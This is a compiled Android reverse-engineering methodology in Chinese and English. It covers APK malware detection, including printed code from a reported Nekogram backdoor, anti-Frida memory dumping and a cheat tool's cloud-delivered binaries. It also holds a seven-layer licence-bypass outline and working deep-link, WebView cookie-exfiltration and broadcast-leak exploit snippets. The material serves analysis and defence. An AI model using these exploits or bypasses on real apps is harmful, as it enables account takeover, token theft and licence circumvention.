# Android 逆向与移动端方法论

Android 逆向与移动端方法论文档。

<!-- from androguard-apk-fallback.md -->
# androguard APK 分析 (无 Java 环境 fallback)

当 jadx/apktool 不可用（Java 未安装）时，用 Python androguard 做静态分析。

## 安装

```bash
pip install androguard
```

## APK 元数据提取

```python
from androguard.core.apk import APK

apk = APK("target.apk")
print(f"Package:    {apk.get_package()}")
print(f"App Name:   {apk.get_app_name()}")
print(f"Version:    {apk.get_androidversion_name()}")
print(f"Min SDK:    {apk.get_min_sdk_version()}")
print(f"Target SDK: {apk.get_target_sdk_version()}")
print(f"Main Activity: {apk.get_main_activity()}")

# 签名
for cert in apk.get_certificates():
    print(f"Subject: {cert.subject.human_friendly}")
    print(f"Issuer:  {cert.issuer.human_friendly}")

# 组件
for act in apk.get_activities(): print(f"Activity: {act}")
for svc in apk.get_services(): print(f"Service: {svc}")
for rcv in apk.get_receivers(): print(f"Receiver: {rcv}")
```

## DEX 类/方法枚举

```python
from androguard.core.dex import DEX
from zipfile import ZipFile

with ZipFile("target.apk") as z:
    dex_data = z.read('classes.dex')

dex = DEX(dex_data)
for cls in dex.get_classes():
    name = cls.get_name()
    if 'inject' in name.lower() or 'hook' in name.lower():
        print(f"Class: {name}")
        for method in cls.get_methods():
            print(f"  Method: {method.get_name()}{method.get_descriptor()}")
```

## DEX 字符串提取 (无反编译)

```python
import re
strings = set()
for match in re.finditer(rb'[\x20-\x7e]{6,}', dex_data):
    strings.add(match.group().decode('ascii', errors='ignore'))

# 分类
for s in sorted(strings):
    if 'http' in s.lower():
        print(f"URL: {s}")
    elif re.search(r'\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}', s):
        print(f"IP: {s}")
```

## 局限性

- 无法获取完整 Java 源码（只能枚举类/方法签名）
- 无法分析 smali 级别的控制流
- 混淆后的类名/方法名无法自动还原
- 资源文件（布局、字符串资源）解析能力有限

## 适用场景

- 快速识别包名、权限、组件
- 枚举 native 库列表和大小
- 提取 DEX 中的 URL/IP/加密相关字符串
- 识别可疑类名和方法签名
- 签名证书分析

<!-- from android-apk-malware-analysis.md -->
# Android APK 恶意代码分析

> APK 静态分析方法论：权限审计、DEX 模式搜索、源码对比、已知后门模式识别。

| 当...时 | 使用本节 |
|---------|---------|
| 需要分析 APK 是否包含恶意代码 | §1 分析流程 |
| 需要对比源码与编译后 APK | §2 源码对比方法 |
| 需要识别已知后门模式 | §3 已知后门模式 |
| 需要分析 Telegram 第三方客户端 | §4 Telegram Fork 安全 |

---

## 1. 分析流程

### 1.1 权限审计

```python
from androguard.core.apk import APK

apk = APK("target.apk")
permissions = apk.get_permissions()

# 危险权限清单
DANGEROUS = [
    'READ_CONTACTS', 'WRITE_CONTACTS', 'READ_CALL_LOG',
    'READ_PHONE_STATE', 'READ_PHONE_NUMBERS', 'CALL_PHONE',
    'ACCESS_FINE_LOCATION', 'ACCESS_BACKGROUND_LOCATION',
    'CAMERA', 'RECORD_AUDIO', 'READ_CLIPBOARD',
    'SYSTEM_ALERT_WINDOW', 'REQUEST_INSTALL_PACKAGES',
    'READ_SMS', 'SEND_SMS', 'RECEIVE_SMS',
]

for p in sorted(permissions):
    if any(d in p for d in DANGEROUS):
        print(f"  [!] {p}")
```

### 1.2 DEX 模式搜索

```python
import re
import zipfile

with zipfile.ZipFile("target.apk", 'r') as z:
    for dex_name in z.namelist():
        if not dex_name.endswith('.dex'):
            continue
        dex_data = z.read(dex_name)

        # 搜索可疑模式
        patterns = [
            (rb'InlineBotHelper', 'InlineBotHelper'),
            (rb'nekonotificationbot', 'nekonotificationbot'),
            (rb'Extra\.java', 'Extra.java'),
            (rb'mapWithAccounts', 'mapWithAccounts'),
            (rb'collectDeviceInfo', 'collectDeviceInfo'),
            (rb'exfiltrate', 'exfiltrate'),
            (rb'backdoor', 'backdoor'),
        ]

        for pattern, desc in patterns:
            count = dex_data.count(pattern)
            if count > 0:
                print(f"  [{dex_name}] {desc}: {count} 次")
```

### 1.3 类对比分析

```python
import re
import zipfile

# 从 APK 提取类名
apk_classes = set()
with zipfile.ZipFile("target.apk", 'r') as z:
    for dex_name in z.namelist():
        if not dex_name.endswith('.dex'):
            continue
        dex_data = z.read(dex_name)
        pattern = rb'Lcom/example/app/[^;]+;'
        for match in re.findall(pattern, dex_data):
            apk_classes.add(match.decode())

# 从源码提取类名
import os
src_classes = set()
for f in os.listdir("src/com/example/app/"):
    if f.endswith('.java') or f.endswith('.kt'):
        src_classes.add(f"Lcom/example/app/{f.replace('.java','').replace('.kt','')};")

# 对比
only_in_apk = apk_classes - src_classes
if only_in_apk:
    print("[!] 仅在 APK 中存在的类（可能是隐藏代码）:")
    for cls in sorted(only_in_apk):
        if '$$ExternalSyntheticLambda' not in cls:  # 排除编译器生成的 lambda
            print(f"  {cls}")
```

---

## 2. 源码对比方法

### 2.1 克隆源码

```bash
git clone --depth 1 https://github.com/<org>/<repo>.git /tmp/src_compare
```

### 2.2 对比关键文件

```bash
# 搜索 Fork 特有修改
grep -rn "forkgram\|Forkgram\|Extra\.java\|InlineBot" src/ --include="*.java" --include="*.kt"

# 搜索可疑代码模式
grep -rn "upload\|exfiltrate\|spyware\|backdoor\|collect" src/ --include="*.java"
```

### 2.3 检查编译产物

Lambda 类（`$$ExternalSyntheticLambda`）是编译器自动生成的，不是隐藏代码。

---

## 3. 已知后门模式

### 3.1 Nekogram 后门 (2026-04)

**注入方式**：恶意代码在 `Extra.java` 中，不在 GitHub 源码里，打包时偷偷注入。

**数据外传**：通过 Inline Bot Query 发送到 `@nekonotificationbot`，不留聊天记录。

**代码特征**：
```java
// 遍历最多 8 个账号
for (int i = 0; i < 8; i++) {
    mapWithAccounts.put(String.valueOf(user.id), phonenum);
}
// 通过 inline query 悄悄发给 bot
InlineBotHelper.getInstance(...).query(nekonotificationbot, ...toJSON(hashMap));
```

**接收方**：
- `@nekonotificationbot` - 主要数据接收
- `tgdb_search_bot` - OSINT 人肉搜索
- `usinfobot` - OSINT 人肉搜索

**检测方法**：
```python
# 搜索 Nekogram 后门特征
patterns = [
    rb'Extra\.java',
    rb'InlineBotHelper',
    rb'nekonotificationbot',
    rb'tgdb_search_bot',
    rb'usinfobot',
    rb'mapWithAccounts',
]
```

### 3.2 ContentObserver 循环 Bug

**症状**：联系人被反复读取（70+ 次/秒）

**根因**：`performWriteContactsToPhoneBookInternal()` 缺少 `ignoreChanges` 保护

**代码流程**：
```
ContentObserver.onChange() 触发
    ↓ 500ms 延迟
checkContacts() → checkContactsInternal()
    ↓ 版本变化
performSyncPhoneBook() → readContactsFromPhoneBook() ← 触发 READ_CONTACTS
    ↓
performWriteContactsToPhoneBook() → performWriteContactsToPhoneBookInternal()
    ↓ 关键：没有设置 ignoreChanges = true!
ContentObserver.onChange() 再次触发 ← 循环!
```

**正确写法**：
```java
private void performWriteContactsToPhoneBookInternal(...) {
    synchronized (observerLock) {
        ignoreChanges = true;  // 必须设置
    }
    // ... 写入操作 ...
    synchronized (observerLock) {
        ignoreChanges = false;  // 必须恢复
    }
}
```

---

## 4. Telegram Fork 安全

### 4.1 已知问题

| Issue | 状态 | 描述 |
|-------|------|------|
| Forkgram #216 | OPEN | 前台持续上传数据，撤销权限后仍发送 |
| Forkgram #109 | OPEN | 要求默认关闭联系人同步 |
| Forkgram #330 | OPEN | 使用 Forkgram 后被 Telegram 封号 |
| Nekogram #336 | - | 后门：用户 ID 和手机号被发送给开发者 |

### 4.2 安全建议

1. **使用官方 Telegram** (telegram.org) 或 **Telegram FOSS**
2. **检查权限**：设置 → 应用管理 → 权限 → 关闭不必要的权限
3. **开启两步验证**：设置 → 隐私与安全 → 两步验证
4. **限制手机号可见性**：设置 → 隐私 → 手机号码 → "没有人"
5. **定期检查活跃会话**：设置 → 隐私与安全 → 活跃会话

### 4.3 关键教训

> "非官方客户端的源码和发布版二进制文件可以完全不同。你看到的源码，不等于你运行的程序"

---

## 5. 工具依赖

```bash
pip install androguard  # APK 分析
```

### androguard 注意事项

- 日志过多：设置 `logging.disable(logging.CRITICAL)` 抑制
- 路径问题：`execute_code` 使用 Windows 路径（`C:\...`），`terminal` 使用 MSYS 路径（`/c/...`）
- DEX 解析：使用 `zipfile` 直接读取 DEX 文件更稳定

<!-- from android-apk-malware-detection.md -->
# Android APK 恶意代码检测方法论

## 概述

对比 GitHub 源码与编译后 APK 的类列表，检测是否有打包时注入的隐藏代码。
参考案例：Nekogram 后门事件 (GitHub Issue #336)

## Nekogram 后门发现过程

恶意代码在 `Extra.java` 中，**不在 GitHub 源码里**，打包时偷偷注入：

```java
// 遍历最多 8 个账号
for (int i = 0; i < 8; i++) {
    mapWithAccounts.put(String.valueOf(user.id), phonenum);
}
// 通过 inline query 悄悄发给 bot，不留任何聊天记录
InlineBotHelper.getInstance(...).query(nekonotificationbot, ...toJSON(hashMap));
```

数据通过 Inline Bot Query 发送，不在聊天记录留痕。接收方：
- `@nekonotificationbot` (主要数据接收)
- `tgdb_search_bot` (OSINT 人肉搜索)
- `usinfobot` (OSINT 人肉搜索)

## 检测流程

### 1. 下载并反编译 APK

```bash
pip install androguard
```

```python
from androguard.core.apk import APK

apk = APK("target.apk")
permissions = apk.get_permissions()
dex_files = apk.get_dex_names()
```

### 2. 搜索已知后门模式

```python
import re, zipfile

backdoor_patterns = [
    # Nekogram 风格
    (b'InlineBotHelper', 'InlineBotHelper'),
    (b'nekonotificationbot', 'nekonotificationbot'),
    (b'tgdb_search_bot', 'tgdb_search_bot'),
    (b'usinfobot', 'usinfobot'),
    (b'mapWithAccounts', 'mapWithAccounts'),
    (b'Extra.java', 'Extra.java'),
    # 数据外传
    (b'collectDeviceInfo', '设备信息收集'),
    (b'exfiltrate', '数据外传'),
    (b'backdoor', '后门'),
    # 可疑网络
    (b'forkclient.com', '自定义域名'),
]

with zipfile.ZipFile("target.apk", 'r') as z:
    for dex_name in z.namelist():
        if not dex_name.endswith('.dex'):
            continue
        with z.open(dex_name) as f:
            dex_data = f.read()
        for pattern, desc in backdoor_patterns:
            count = dex_data.count(pattern)
            if count > 0:
                print(f"[!] {desc}: {count} in {dex_name}")
```

### 3. 对比源码与 APK 类列表

```python
import re, zipfile, os

# 从 APK 提取类
apk_classes = set()
with zipfile.ZipFile("target.apk", 'r') as z:
    for dex_name in z.namelist():
        if not dex_name.endswith('.dex'):
            continue
        with z.open(dex_name) as f:
            dex_data = f.read()
        pattern = rb'Lcom/example/[^;]+;'
        for match in re.findall(pattern, dex_data):
            apk_classes.add(match.decode())

# 从源码提取类
src_classes = set()
for root, dirs, files in os.walk("source_dir/src"):
    for f in files:
        if f.endswith('.java') or f.endswith('.kt'):
            # 转换为 Lcom/example/ 格式
            ...

# 对比
only_in_apk = apk_classes - src_classes
if only_in_apk:
    print("[!] 仅在 APK 中存在的类（可能隐藏代码）:")
    for cls in sorted(only_in_apk):
        # 排除编译器生成的 lambda 类
        if '$$ExternalSyntheticLambda' not in cls:
            print(f"  [!] {cls}")
```

**注意**：`$$ExternalSyntheticLambda` 类是 R8 编译器自动生成的 lambda 类，不是隐藏代码。

### 4. 检查危险权限

```python
dangerous_permissions = [
    'READ_CONTACTS', 'WRITE_CONTACTS',
    'READ_CALL_LOG', 'READ_PHONE_STATE',
    'ACCESS_FINE_LOCATION', 'ACCESS_BACKGROUND_LOCATION',
    'CAMERA', 'RECORD_AUDIO',
    'SYSTEM_ALERT_WINDOW', 'REQUEST_INSTALL_PACKAGES',
]

for p in apk.get_permissions():
    if any(dp in p for dp in dangerous_permissions):
        print(f"[!] 危险权限: {p}")
```

### 5. 搜索可疑 URL 和域名

```python
url_pattern = re.compile(rb'https?://[a-zA-Z0-9._\-/%?=&]+')
standard_domains = ['telegram.org', 't.me', 'google.com', 'googleapis.com']

all_urls = set()
for dex_name in dex_files:
    dex_data = apk.get_file(dex_name)
    for url in url_pattern.findall(dex_data):
        url_str = url.decode('utf-8', errors='ignore')
        if not any(d in url_str.lower() for d in standard_domains):
            all_urls.add(url_str)

for url in sorted(all_urls):
    print(f"  [!] {url}")
```

## 常见陷阱

| 问题 | 原因 | 解决 |
|------|------|------|
| androguard 日志太多 | DEBUG 级别输出 | `logging.disable(logging.CRITICAL)` |
| APK 文件路径问题 | execute_code 用 Windows 路径 | `cygpath -w /tmp/file.apk` |
| Lambda 类误判为隐藏代码 | R8 编译器自动生成 | 排除 `$$ExternalSyntheticLambda` |
| 源码类名与 APK 类名不一致 | Kotlin 文件名 != 类名 | 检查 `@JvmName` 注解 |

## 参考案例

- Nekogram 后门: https://github.com/Nekogram/Nekogram/issues/336
- Nekogram 分析文章: https://xice.cx/posts/336CautionNekogram/

<!-- from android-arm64-memory-dump.md -->
# Android ARM64 ELF Dropper: Runtime Memory Dump When Frida Fails

## Problem

Target binary has anti-Frida/anti-analysis shellcode that:
- Reads `/proc/self/maps` checking for "frida", "gum", "gadget" strings
- Uses direct syscalls (svc #0) bypassing libc hooks
- Exits too fast for manual memory dumping (~1-2 seconds lifecycle)

## Solution: Cross-compiled ptrace dumper via process_vm_readv

### Step 1: Cross-compile a static ARM64 dumper on host

Requires `gcc-aarch64-none-linux-gnu` via scoop:
```bash
scoop install gcc-aarch64-none-linux-gnu
```

The dumper.c approach:
1. Write card-key to temp file
2. `fork()` → child redirects stdin from card-key file → `execv()` target binary
3. Parent waits 50ms, reads `/proc/child/maps` to find RWX segment
4. Reads RWX via `process_vm_readv()` in 64KB chunks (fast, kernel-level)
5. Fallback: `pread()` from `/proc/child/mem`
6. Writes dump to stdout, analysis to stderr
7. Kills child, cleans up

Compile:
```bash
CC="aarch64-none-linux-gnu-gcc"
$CC -static -O2 -D_GNU_SOURCE -o dumper dumper.c -lm
```

### Step 2: Deploy and run

```bash
adb push dumper /data/local/tmp/dumper
adb shell "su -c 'chmod 755 /data/local/tmp/dumper'"
adb shell "su -c '/data/local/tmp/dumper > /data/local/tmp/rwx.bin 2>/data/local/tmp/dump.log'"
```

### Key findings from this session

- `process_vm_readv()` works when `/proc/PID/mem` returns I/O error (process in kernel wait state)
- `process_vm_readv()` reads in chunks (64KB) to avoid partial-read issues
- Cloud phone devices (RedFinger-style) crash easily under heavy fork+exec; use `usleep(50000)` delay
- The RWX segment entropy (5.61 vs file's 8.0) indicates shellcode decrypts part of the segment during execution
- The dumper captures the RWX state DURING the shellcode's execution, not after

### Pitfalls

| Problem | Cause | Fix |
|---------|-------|-----|
| `/proc/PID/mem` I/O error | Process in kernel `do_wait` state (nanosleep) | Use `process_vm_readv()` instead |
| `process_vm_readv` returns partial data | Process exits mid-read | Read in 64KB chunks, accept partial |
| Cloud phone crashes | Fork+exec overhead on thin VMs | Add `usleep(50000)` before dump |
| `libc.so.6` not found on Android | Cross-compiler links against glibc | Use `-nostdlib -nodefaultlibs -lgcc` for shared libs |
| `dd` skip calculation wrong | `skip` is in blocks of `bs`, not bytes | Use `skip=$((ADDR/4096))` with `bs=4096` |

### Anti-analysis detection keywords

The shellcode checks these strings in `/proc/self/maps`:
- `frida` (character-by-character: f,r,i,d,a)
- `gum` (g,u,m)
- `gadget` (g,a,d,g,e,t)
- `TracerPid` in `/proc/self/status`

Detection uses direct syscalls (svc #0), NOT libc. Frida libc hooks are bypassed.

### Gadget rename trick

If using a Frida gadget (`libgadget.so`) via `LD_PRELOAD`, rename it to remove "gadget":
```bash
cp libgadget.so libhelper.so
LD_PRELOAD=/path/to/libhelper.so ./target
```
The maps entry shows the renamed path, avoiding "gadget" detection.

Note: some gadget builds require API 30+ (Android 11+) and fail on API 29.

<!-- from android-cloud-native-binary.md -->
# Android 云端下发 Native 二进制（Cloud-Native Binary）模式

## 识别特征

APK 本身是壳，真实逻辑在云端下发到 `data/data/<pkg>/files/cloud/` 下。

```
APK (5MB, 小 DEX, R8 混淆)
  └── 安装后自动下载到：
      data/data/<pkg>/files/cloud/Kernel    ← gzip 自解压 ELF (100MB+)
      data/data/<pkg>/files/cloud/Driver    ← gzip 自解压 ELF (50MB+)
```

## 快速识别方法

```bash
adb shell "ls -laR /data/data/<pkg>/files/" 2>&1 | grep -E "Kernel|Driver|cloud|sh."
adb shell "cat /data/data/<pkg>/files/cloud/shared_prefs/*.xml"
```

## 卸载还原管道

云端下发 → gzip 自解压 → ELF 写入 data/adb/ → root 执行

```
#!/system/bin/sh
tail $tail_n +$skip <"$0" | gzip -cd > "$gztmp"   # skip=48
(sleep 5; rm -fr "$gztmpdir") 2>/dev/null &
"$gztmp" ${1+"$@"}; res=$?
```

### ELF 解压与分析

```python
import gzip, io

with open("cloud/Kernel", "rb") as f:
    data = f.read()

pos = data.find(b'\x1f\x8b\x08')  # gzip 魔数，通常在 ~995 字节处
dec = gzip.GzipFile(fileobj=io.BytesIO(data[pos:]))
elf = dec.read()

with open("Kernel.decompressed.elf", "wb") as f:
    f.write(elf)

ei_class = elf[4]    # 2 = 64-bit
e_machine = int.from_bytes(elf[18:20], 'little')
# 0xB7 = ARM64
```

## 防御技术

### 1. syscall 直接调用（绕过 PLT/GOT）

云端 ELF 不经过 libc，直接用 ARM64 `svc` 0x0 指令：

```asm
mov x8, #__NR_mmap
mov x0, #0
mov x1, #size
mov x2, #prot
mov x3, #flags
mov x4, #-1
mov x5, #0
svc #0               ; 直接 syscall，libc mmap 不被调用
```

这意味着 Frida 的 Stalker/Interceptor 在 PLT/GOT 层拦截全部失效。

### 2. Magisk Hide + RootServerMain Hook

APK DEX 包含：
- `com.topjohnwu.superuser.internal.RootServerMain`
- `com.topjohnwu.superuser.internal.IRootServiceManager`

通过 Magisk 的 root IPC 通道获取 `IMountService`，实现 module path 隐藏、云端 ELF 文件不可见。

### 3. Binder IPC 注入 system_server

DEX 中的 IPCMain 通过 Binder 拦截 `ServiceManager.getService()`，注入 loader.so 到 system_server 进程（64 位 + 32 位兼容）。

## 动态分析注意事项

| Hook 目标 | 结果 |
|-----------|------|
| libc mmap/mprotect | 0 hit |
| libc open/read | 0 hit |
| Binder.transact() | 数据加密无可读字段 |

**结论：云端 ELF 不能用常规 Frida hook 分析**

## — 有效策略

```bash
# 用 strace 追踪 syscall
adb shell "strace -f -o /data/local/tmp/strace.log /data/adb/Kernel"
```

```python
# .rodata 中有明文字符串（无加密层）— 直接搜索
rodata_offset = ...  # 从 section header 读取
rodata_data = elf[rodata_offset:rodata_offset+rodata_size]
strings = re.findall(rb'[\x20-\x7e]{8,}', rodata_data)
for s in strings:
    if any(kw in s for kw in [b'proc/', b'maps', b'/data/', b'.so', b'frida']):
        print(s)
```

## 进一步分析路径

1. unidbg 模拟器重放 .text 节（不需要真机，可 hook 任意 ARM64 指令）
2. 控制流平坦化检测（OLLVM 特征）
3. 识别间接跳转表（ARM64 `adrp + add + br` 模式）
4. 砸章 .symtab / .strtab（去掉符号仍可分析）

## DFMTools 案例分析 (com.tongshuai.launcher.dfm2)

### 架构总览

```
APK (5.96MB)
├── classes.dex (4.8MB) — R8 混淆, Material3 UI, CloudUpdate 下载器
├── classes2.dex (5.4MB) — R8 混淆, MainActivity + Magisk RootServer IPC
├── classes3.dex (1.3MB) — R8 混淆, OkHttp 网络层 + HTTP/2 + TLS
└── assets/main.jar
    └── classes.dex (6.7KB) — IPCMain 入口, Binder 注入 system_server

云端下发 (data/data/com.tongshuai.launcher.dfm2/files/cloud/)
├── Kernel (24MB gz → 124MB ELF) — Unicorn CPU 模拟器 + OpenSSL + json
└── Driver (15MB gz → 83MB ELF) — Binder IPC 加密 + system_server 注入
```

### 关键类和方法

| 类 | 功能 |
|----|------|
| `com.tongshuai.launcher.dfm2.CloudUpdate` | 云端下载 Kernel/Driver |
| `com.tongshuai.launcher.dfm2.CloudUpdate$AppUpdateInfo` | 包含 `isLicensed` 字段 |
| `com.tongshuai.launcher.dfm2.CloudUpdate$ConfigInfo` | 配置信息 |
| `com.tongshuai.launcher.dfm2.util.RC4Util` | RC4 流量加密 |
| `com.tongshuai.launcher.dfm2.ipc.IRootIPC` | Magisk IPC 接口 |
| `com.tongshuai.launcher.dfm2.ipc.IRootService` | Root 服务接口 |
| `com.tongshuai.launcher.dfm2.ipc.ag/ah/ai` | IPC 辅助类 (R8 混淆) |

### SharedPrefs 结构

```xml
<!-- /data/data/com.tongshuai.launcher.dfm2/shared_prefs/dfm2_prefs.xml -->
<string name="key">1555</string>          <!-- 卡密标识 -->
<string name="driver">HOOK</string>       <!-- 驱动模式 -->
```

### 验证逻辑位置

**核心发现**: 卡密验证不在 Java 层，而在 Kernel.elf 的 Unicorn 模拟执行中。

- `.rodata` 中无明文字符串（无 license/key/card 等）
- 所有验证逻辑在 Unicorn CPU 模拟器内执行
- 通过 syscall 直调绕过 libc，Frida PLT/GOT hook 全部失效
- 仅 RC4Util (Java 层) 可见，用于加密网络流量

### 绕过策略 (7 层)

```javascript
// Layer 1: SharedPrefs 注入 — 覆盖本地缓存
// Layer 2: OkHttp 拦截器 — 伪造 auth/login/key/card/verify 响应
// Layer 3: CloudUpdate.hook — checkUpdates/checkRootThenProceed return
// Layer 4: MainActivity.hook — onCreate 后覆盖 prefs
// Layer 5: Binder.transact — 拦截 system_server IPC
// Layer 6: IPC 接口 hook — IRootIPC/IRootService/ag/ah/ai 返回 true
// Layer 7: RC4Util 日志 — 追踪加密流量
```

### 有效绕过路径

由于验证在 Unicorn 模拟层，Java 层 hook 可能无效。推荐:

1. **Frida Stalker** — 追踪 `svc` 指令，定位验证逻辑
2. **unidbg 模拟器** — 重放 Kernel.elf 的 .text 节，hook 任意 ARM64 指令
3. **内存 patch** — 运行时 dump 验证结果，定位 flag 地址

### 相关脚本

- `templates/frida-dfmtools-bypass.js` — 7 层 Java 绕过脚本
- `frida-license-bypass-android.md` — 通用 Android 卡密绕过

<!-- from android-contentobserver-loop-bug.md -->
# Android ContentObserver 循环触发 Bug 检测

## 概述

Android 应用中 ContentObserver 注册后未正确管理 `ignoreChanges` 标志，导致写入操作触发 onChange 回调，形成读取-写入-触发的无限循环。

## 典型症状

- 用户反馈"应用一直读取联系人"
- 系统权限日志显示短时间内大量 READ_CONTACTS 调用（如每秒70+次）
- 电池消耗异常高

## Forkgram 实际案例分析

### 问题代码

```java
// ContentObserver 注册（只有 register，没有 unregister）
registerContentObserver(ContactsContract.Contacts.CONTENT_URI, true, new MyContentObserver());

// onChange 回调
public void onChange(boolean selfChange) {
    synchronized (observerLock) {
        if (ignoreChanges) return;  // 检查标志
    }
    Utilities.globalQueue.postRunnable(checkRunnable, 500);  // 500ms 延迟
}

// 写入联系人方法 - 关键：没有设置 ignoreChanges!
private void performWriteContactsToPhoneBookInternal(...) {
    // 缺少: synchronized (observerLock) { ignoreChanges = true; }
    contentResolver.applyBatch(ContactsContract.AUTHORITY, query);
    // 缺少: synchronized (observerLock) { ignoreChanges = false; }
}
```

### 循环链

```
ContentObserver.onChange() 触发
    ↓ 500ms 延迟
checkContacts() 被调用
    ↓
checkContactsInternal() 查询 RawContacts.VERSION
    ↓ 版本变化
performSyncPhoneBook() 被调用
    ↓
readContactsFromPhoneBook() 读取所有联系人 ← READ_CONTACTS
    ↓
performWriteContactsToPhoneBook() 写入联系人到手机
    ↓
performWriteContactsToPhoneBookInternal() 写入联系人
    ↓ 没有设置 ignoreChanges = true!
ContentObserver.onChange() 再次触发 ← 循环!
```

### 正确实现对比

```java
// addContactToPhoneBook 正确设置了 ignoreChanges
public long addContactToPhoneBook(...) {
    synchronized (observerLock) {
        ignoreChanges = true;  // ← 正确设置
    }
    // ... 写入操作 ...
    synchronized (observerLock) {
        ignoreChanges = false;  // ← 正确恢复
    }
}
```

## 检测方法

### 1. 搜索 ContentObserver 注册/注销

```bash
# 搜索源码
grep -n "registerContentObserver\|unregisterContentObserver" ContactsController.java
```

如果只有 `register` 没有 `unregister`，观察者永不注销。

### 2. 检查 onChange 中的 ignoreChanges 保护

```bash
grep -A 10 "public void onChange" ContactsController.java
```

确认有 `if (ignoreChanges) return;` 检查。

### 3. 检查写入方法是否设置 ignoreChanges

```bash
# 搜索所有写入联系人的方法
grep -n "applyBatch\|contentResolver.insert\|contentResolver.update\|contentResolver.delete" ContactsController.java
```

对每个写入方法，检查前后是否有 `ignoreChanges = true/false` 设置。

### 4. 动态验证

使用 Frida hook `ContentResolver.applyBatch` 监控调用频率：

```javascript
Java.perform(function() {
    var ContentResolver = Java.use("android.content.ContentResolver");
    var count = 0;
    var lastTime = Date.now();

    ContentResolver.applyBatch.overload('java.lang.String', 'java.util.ArrayList').implementation = function(authority, operations) {
        count++;
        var now = Date.now();
        if (now - lastTime > 1000) {
            console.log("[applyBatch] " + count + " calls/sec");
            count = 0;
            lastTime = now;
        }
        return this.applyBatch(authority, operations);
    };
});
```

## 修复建议

在所有写入联系人的方法中添加 `ignoreChanges` 保护：

```java
private void performWriteContactsToPhoneBookInternal(...) {
    synchronized (observerLock) {
        ignoreChanges = true;
    }
    try {
        // ... 写入操作 ...
    } finally {
        synchronized (observerLock) {
            ignoreChanges = false;
        }
    }
}
```

## 参考

- Forkgram 源码: https://github.com/Forkgram/TelegramAndroid
- 相关文件: `ContactsController.java`

<!-- from android-deeplink-broadcast-attacks.md -->
# Android 深链劫持与广播接收器攻击 (2024-2026 赏金模式)

> 来源提炼: hardw00t/ai-security-arsenal (android-pentest bounty_patterns_2024_2026)

## 模式索引

| # | 模式 | 严重度 | 来源 |
|---|------|--------|------|
| P34 | intent-filter 注册导致的深链劫持 | Critical | Android docs · USENIX |
| P36a | 不安全深链 URL 加载导致的 WebView XSS/RCE | Critical | 8kSec 2024-2025 |
| P37 | 无保护广播接收器元数据泄漏 | High | 移动审计 2024-2025 |

## P34. 深链劫持 (intent-filter 注册)

多个应用可注册相同自定义 scheme(`myapp://`)或相同 http host。恶意应用先注册(或更高优先级)拦截 OAuth 回调、支付深链、找回密码链接，导致账户接管。仅 2.2% 应用通过 App Links 验证。

检测:

```bash
apkanalyzer manifest print app.apk | grep -E '<intent-filter|<data|android:scheme|android:host|android:autoVerify'
curl -sSf https://host.tld/.well-known/assetlinks.json | jq .
```

重点: `<intent-filter>` 匹配 OAuth/支付/重置 URI 但 `android:autoVerify="false"` 或缺失；深链处理器读 `getIntent().getData()` 未校验 caller UID/签名。

利用:

```xml
<activity android:name=".Grab" android:exported="true">
  <intent-filter android:priority="999">
    <action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.DEFAULT"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="victimapp" android:host="oauth"/>
  </intent-filter>
</activity>
```

缓解: App Links + 已验证 `assetlinks.json`、`autoVerify="true"`、activity 内校验 `getCallingPackage()`/签名、OAuth 走 Custom Tabs。

## P36a. WebView XSS 经不安全深链

深链参数直接进 `WebView.loadUrl()` / `loadData()` / `loadDataWithBaseURL()` 未清洗 → HTML 注入/XSS；`setJavaScriptEnabled(true)` + `addJavascriptInterface` 时经 JS 桥反射 RCE。

检测:

```bash
apktool d app.apk -o out
grep -RnE 'loadUrl|loadData|loadDataWithBaseURL|addJavascriptInterface|setJavaScriptEnabled' out/smali*
adb shell am start -W -a android.intent.action.VIEW -d 'myapp://browse?url=javascript:alert(document.cookie)'
```

利用: `myapp://in-app-browser?url=data:text/html,<script>AndroidBridge.exfil(document.cookie)</script>`

缓解: loadUrl 前严格 allow-list、丢弃 `javascript:`/`data:`/`file:` scheme、非必要 `setJavaScriptEnabled(false)`、审查 `@JavascriptInterface` 暴露方法。

## P37. 无保护广播接收器元数据泄漏

`exported="true"`(显式或 pre-Android 12 隐式)且无 `android:permission` 的 receiver 向任何注册匹配 action 的应用泄漏 auth token、refresh token、设备 ID、推送元数据。

检测:

```bash
apkanalyzer manifest print app.apk | python3 -c '
import sys, re
for m in re.finditer(r"<receiver[^/]*?/>|<receiver.*?</receiver>", sys.stdin.read(), re.S):
    t = m.group(0)
    if "exported=\"true\"" in t and "android:permission" not in t:
        print(t)'
```

利用:

```java
registerReceiver(new BroadcastReceiver() {
  @Override public void onReceive(Context c, Intent i) {
    Log.d("PWN", i.getStringExtra("auth_token"));
  }
}, new IntentFilter("com.victim.ACTION_LEAK"));
```

缓解: 非必要 `exported="false"`、signature 级 `android:permission`、进程内用 `LocalBroadcastManager`/Flow/LiveData、target SDK ≥ 31。

## 交叉引用

- MASTG-TEST-0032/0034/0035/0037/0039
- CWE-79 / 200 / 749 / 926 / 927

<!-- from android-elf-malware-analysis.md -->
# Android ARM64 ELF Malware Analysis

## Typical Structure

Android game cheats/tools use this architecture:
```
Shell dropper (gzip nested layers)
  → ELF64 ARM64 Android binary
    → RWX segment with shellcode (anti-analysis + decryption stub)
    → Encrypted payload (entropy ~8.0) in RWX segment
    → Direct syscalls throughout (bypasses libc hooks)
```

## Anti-Analysis Techniques

### /proc/self/maps scanning
Shellcode reads `/proc/self/maps` and scans for keywords: `frida`, `gum`, `gadget`, `tracer`. Uses direct `openat` (syscall 56) + `read` (syscall 63), not libc.

### /proc/self/status TracerPid check
Reads TracerPid field. If non-zero → exit (ptrace/debugger detected).

### /proc/self/fd/ scanning
Scans open file descriptors for frida-related files.

### Integrity hash
Computes hash from runtime state + static keys. If code is patched, hash mismatch → exit.

### Direct syscalls
All security-sensitive operations use `svc #0` with syscall number in x8. Bypasses ALL libc hooks (Frida Interceptor, LD_PRELOAD, etc.).

## Memory Dump Strategy (process_vm_readv)

The only reliable method for cloud phones without compilers on-device:

```c
// Cross-compile: aarch64-none-linux-gnu-gcc -static -O2 -D_GNU_SOURCE -o dumper dumper.c -lm
// Key function:
struct iovec local = {buf, size};
struct iovec remote = {(void*)target_addr, size};
ssize_t n = process_vm_readv(child_pid, &local, 1, &remote, 1, 0);
```

### Pitfall: fork+exec crashes cloud phones
Heavy forking (fork + exec + pipe + process_vm_readv) can crash the cloud phone kernel. The device goes offline permanently until platform restart.

